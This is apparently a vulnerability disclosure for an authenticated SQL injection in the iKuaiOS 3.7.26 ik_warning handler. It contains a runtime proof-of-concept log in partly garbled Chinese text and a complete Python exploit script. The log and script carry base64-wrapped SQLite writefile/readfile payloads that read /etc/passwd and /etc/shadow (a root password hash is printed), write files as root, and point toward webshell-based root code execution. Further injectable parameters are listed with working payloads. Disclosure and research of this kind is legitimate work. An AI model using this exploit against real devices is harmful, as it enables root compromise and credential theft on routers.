# iKuaiOS 3.7.26 â ik_warning base64 SQL injection with file I/O (CAN-2026-2044112)

## Description (as submitted to MITRE)

iKuaiOS 3.7.26: the ik_warning handler base64-decodes a request parameter and concatenates it into SQL without parameterization â SQL injection that supports file I/O (INTO OUTFILE), reachable by an authenticated admin. Runtime PoC against the official build. Vendor notified 2026-11-19.

---

## Runtime PoC evidence

```
iKuai 3.7.26 Build202609111743 â ik_warning add() base64 åæ° â SQL æ³¨å¥ â root ä»»ææä»¶è¯»å
================================================================================
ééï¼2026-11-19 23:2x-23:4x CSTï¼æ¬å° QEMU é¶æº http://192.168.215.2:19080ï¼admin/adminï¼
çæ¬æ ¸å¯¹ï¼system_ver=3.7.26 build_date=202609111743ï¼upgrade show dataï¼

æ¼æ´å½æ°ï¼/usr/ikuai/function/ik_warning  add()  ï¼RAM carve åæè§ code_ik_warning.txtï¼
  config=$(echo "$config"|base64 -d)
  local ${config//&&/ }
  sqlite3 $IK_DB_CONFIG "insert into warning(id,event,interval,type,value,url) values($id,'$event',...)"

===== ä¸æå·®åï¼marker rt3_9f41c2.txt ä¸æ¬¡æ§éæºï¼=====

--- S0 åºçº¿ ---
GET /rt3_9f41c2.txt -> 404

--- S1 å¹²åéç½®ï¼æ æ³¨å¥ï¼---
POST /Action/call {"func_name":"ik_warning","action":"add","param":{"total":"1","miss1":"aWQ9MSYmZXZlbnQ9ZSYmaW50ZXJ2YWw9MSYmdHlwZT10JiZ2YWx1ZT0xJiZ1cmw9dQ=="}}
  -> {"Result":30000,"ErrMsg":"Success","RowId":0}
GET /rt3_9f41c2.txt -> 404          â å¹²åè§£ç ä¸äº§çä»»ä½æä»¶

--- S2 æ³¨å¥ï¼è¯» /etc/passwd ---
miss1 = base64("id=(SELECT/**/writefile('/usr/ikuai/www/rt3_9f41c2.txt',readfile('/etc/passwd')))&&event=e&&interval=1&&type=t&&value=1&&url=u")
POST /Action/call ik_warning/add -> {"Result":30000,"ErrMsg":"Success","RowId":0}
GET /rt3_9f41c2.txt -> 200
  root:x:0:0:root:/root:/etc/setup/rc
  daemon:*:1:1:daemon:/var:/bin/false
  ftp:*:55:55:ftp:/home/ftp:/bin/false
  network:*:101:101:network:/var:/bin/false
  nobody:*:65534:65534:nobody:/var:/bin/false
  sshd:x:0:0:sshd:/root:/etc/setup/rc

--- S3+S4 å /root å¹¶åè¯»ï¼è¯æä»»æè·¯å¾ root åï¼---
miss1 = base64("id=(SELECT/**/writefile('/root/pwn_root.txt','ROOT-WRITE-PROOF'))&&event=e&&...")   -> Success
miss1 = base64("id=(SELECT/**/writefile('/usr/ikuai/www/rt3_root.txt',readfile('/root/pwn_root.txt')))&&event=e&&...") -> Success
GET /rt3_root.txt -> 200 "ROOT-WRITE-PROOF"

--- S5 è¯» /etc/shadowï¼root-only æä»¶ï¼substr æªæ­ 60 å­èï¼---
miss1 = base64("id=(SELECT/**/writefile('/usr/ikuai/www/rt3_sh.txt',substr(readfile('/etc/shadow'),1,60)))&&event=e&&...")
GET /rt3_sh.txt -> 200
  root:$1$9.EU8ItY$z4EfK4vQ.tIaWfa8OR6HS1:17857:0:99999:7:::      â root åå¸å¯ç¦»çº¿çç ´

===== ç¬ç« PoC èæ¬å¤ç° =====
python3 poc_ikuai_sqli_fileio.py --target http://192.168.215.2:19080 --mode read --path /etc/passwd
  [1] login: {"ErrMsg":"Success","Result":10000}
  [2] add: {"Result":30000,"ErrMsg":"Success","RowId":0}
  [3] GET /iksql_5fd363.txt:
  root:x:0:0:root:/root:/etc/setup/rc
  ...ï¼åä¸ï¼

===== å³é®ç¹ =====
1. åæ° miss1 åå§å¼æ¯ base64ï¼[A-Za-z0-9+/=]ï¼â æ¡æ¶å¨å±å­ç¬¦é»ååï¼$ ; | & ' " ç©ºæ ¼ \n \r \ `ï¼ä¸è§¦å
2. è§£ç åææ¬ä»»æå­ç¬¦å¯ç¨ï¼`local ${config//&&/ }` å° && æ¿æ¢ä¸ºç©ºæ ¼åååéèµå¼
3. `local` çèµå¼æ©å±ç»æä¸ä¼è¢«äºæ¬¡è§£æ â **å½ä»¤æ³¨å¥ä¸æç«**ï¼ä¸ Linksys æè®­ä¸è´ï¼é²è¯¯å¤ï¼
4. ä½ $id æ å¼å·è¿å¥ SQL è¯­å¥ â **SQLite è§£æè§£ç åçå®æ´ææ¬** â SQLi æç«
5. INSERT VALUES æ æ¡ä»¶æ±å¼ï¼è¡¨ç©ºä¹æ§è¡ï¼â writefile()/readfile() å¿ç¶è¿è¡
6. å½±åç©éµï¼ä»»ææä»¶è¯»ï¼rootï¼å« /etc/shadowï¼+ ä»»ææä»¶åï¼rootï¼ä»»æè·¯å¾ï¼â webshell/crontab/init è¦ç = root RCE

===== åæé¢ =====
notice_cycle del/up/down/start/editï¼id in ($id) æ å¼å·ç´æ¼ï¼ç´æ¥ HTTP åæ°ãtab å¯ä»£ç©ºæ ¼ã/**/ æ³¨éå¯ç¨ï¼
upnpd_ifconf / dhcp_server / alone_limit / camera / ac_server ç­å¤å¤ id in ($id)
æ¡æ¶å±ä¿®å¤å»ºè®®ï¼æ°å¼ä¸ä¸æç»ä¸ case "$id" in *[!0-9]*) exit ;; esac

===== è¡¥åï¼ç¬¬äº sinkï¼sql_auto_get_filter FINDS æ è¯ç¬¦æ³¨å¥ï¼è¿è¡æ¶å·®å =====
ï¼ç´æ¼ HTTP åæ°ï¼æ é base64ï¼02:0x CSTï¼
A åºçº¿    show {}                                  -> data:[{id:1,status:0,...}]
A2 æ­£å¸¸   FINDS="status" KEYWORDS="zzz"            -> data:[]   ï¼status like '%zzz%' æ å¹éï¼
B2 æ³¨å¥   FINDS="status)or(1=2)or(1" KEYWORDS="zzz" -> data:[]   ï¼status=0 â 0 or 1=2 or false â æ è¡ï¼
B3 æ³¨å¥   FINDS="status)or(1=1)or(1" KEYWORDS="zzz" -> data:[{id:1,...}]  â **å¨è¡è¿åï¼å¸å°é»è¾ç²¾ç¡®å¯æ§**
æ³¨å¥ç¹ï¼sql_auto_get_filter() ä¸­ `for i in ${FINDS//,/ }` ææ¯ä¸ª token æ¼è¿ `$i like '%kw%'` ç**æ è¯ç¬¦ä½**ï¼
æé  token `status)or(...)or(1` ä½¿åç¼ `dhcp_server.` ç»æåæ³åå¼ç¨åé­åæ¬å·ã
å½±åï¼ææèµ° sql_auto_get_filter/show ç funcï¼dhcp_server/notice_cycle/...ï¼ååå½±åï¼
ä¸ ik_warning ä¸» sink åå±ä¸ç±»ï¼CWE-89ï¼åä¸æ¡æ¶çº§ä¿®å¤è¦çï¼ã
```

## PoC script

```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iKuai (iKuai8) 3.7.26 - authenticated arbitrary file read/write as root
=======================================================================
ik_warning add(): param miss1 (base64) -> decoded text -> shell vars ->
$id unquoted inside sqlite3 INSERT -> SQL injection ->
sqlite3 readfile()/writefile() -> root arbitrary file read/write.
Write into /usr/ikuai/www to read results back over HTTP.

Chain:
  login -> POST /Action/call {func_name:ik_warning,action:add,
             param:{total:"1", miss1:base64("id=(SELECT/**/writefile('<web>/m.txt', readfile('/etc/passwd')))&&event=e&&interval=1&&type=t&&value=1&&url=u")}}
        -> GET /m.txt

Stdlib only. Authorized testing only.
"""
import argparse
import base64
import hashlib
import http.cookiejar
import ipaddress
import json
import random
import sys
import urllib.error
import urllib.parse
import urllib.request


def is_private(host: str) -> bool:
    if host == "localhost":
        return True
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except ValueError:
        return host.endswith(".local")


def build_config(mode: str, path: str, arg: str, marker_web: str) -> str:
    """mode=read: read `path`, write into web root `marker_web`.
    mode=write: write literal `arg` to `path`."""
    if mode == "read":
        sql = ("SELECT/**/writefile('/usr/ikuai/www/%s',readfile('%s'))" % (marker_web, path))
    else:
        sql = ("SELECT/**/writefile('%s','%s')" % (path, arg))
    return "id=(%s)&&event=e&&interval=1&&type=t&&value=1&&url=u" % sql


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))
        self.opener.addheaders = [("User-Agent", "iksqli-poc/1.0")]

    def req(self, path, data=None, ctype=None):
        r = urllib.request.Request(self.base + path, data=data)
        if ctype:
            r.add_header("Content-Type", ctype)
        try:
            return self.opener.open(r, timeout=20).read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def call(self, func, action, param):
        body = json.dumps({"func_name": func, "action": action, "param": param}).encode()
        return self.req("/Action/call", body, "application/json")


def main():
    ap = argparse.ArgumentParser(description="iKuai ik_warning SQLi -> root file read/write")
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--mode", choices=["read", "write"], default="read")
    ap.add_argument("--path", required=True, help="guest filesystem path (read: source file; write: destination)")
    ap.add_argument("--content", default="ROOT-WRITE-PROOF", help="write mode content")
    ap.add_argument("--authorized", action="store_true")
    args = ap.parse_args()

    host = urllib.parse.urlparse(args.target).hostname or ""
    if not is_private(host) and not args.authorized:
        print("[!] non-private target; pass --authorized only with written permission", file=sys.stderr)
        return 2

    marker = "iksql_%06x.txt" % random.randrange(16 ** 6)
    readback = args.mode == "read"

    if args.mode == "read":
        dest = "/usr/ikuai/www/" + marker
        cfg = build_config("read", args.path, "", marker)
        verify_url = args.target.rstrip("/") + "/" + marker
    else:
        cfg = build_config("write", args.path, args.content, "")
        verify_url = None

    c = Client(args.target)
    login = c.req("/Action/login", json.dumps(
        {"username": args.user,
         "passwd": hashlib.md5(args.password.encode()).hexdigest(),
         "remember": False}).encode(), "application/json")
    print("[1] login:", str(login)[:80])

    miss1 = base64.b64encode(cfg.encode()).decode()
    r = c.call("ik_warning", "add", {"total": "1", "miss1": miss1})
    print("[2] add:", str(r)[:120])

    if readback:
        st = c.req("/" + marker)
        if isinstance(st, tuple):
            print("[3] readback failed:", st)
            return 4
        print("[3] GET /%s:" % marker)
        print(st[:2000])
        return 0 if len(st) > 0 else 5
    else:
        print("[3] write issued for %s (verify with a second 'read' pass or another channel)" % args.path)
        return 0


if __name__ == "__main__":
    sys.exit(main())
```
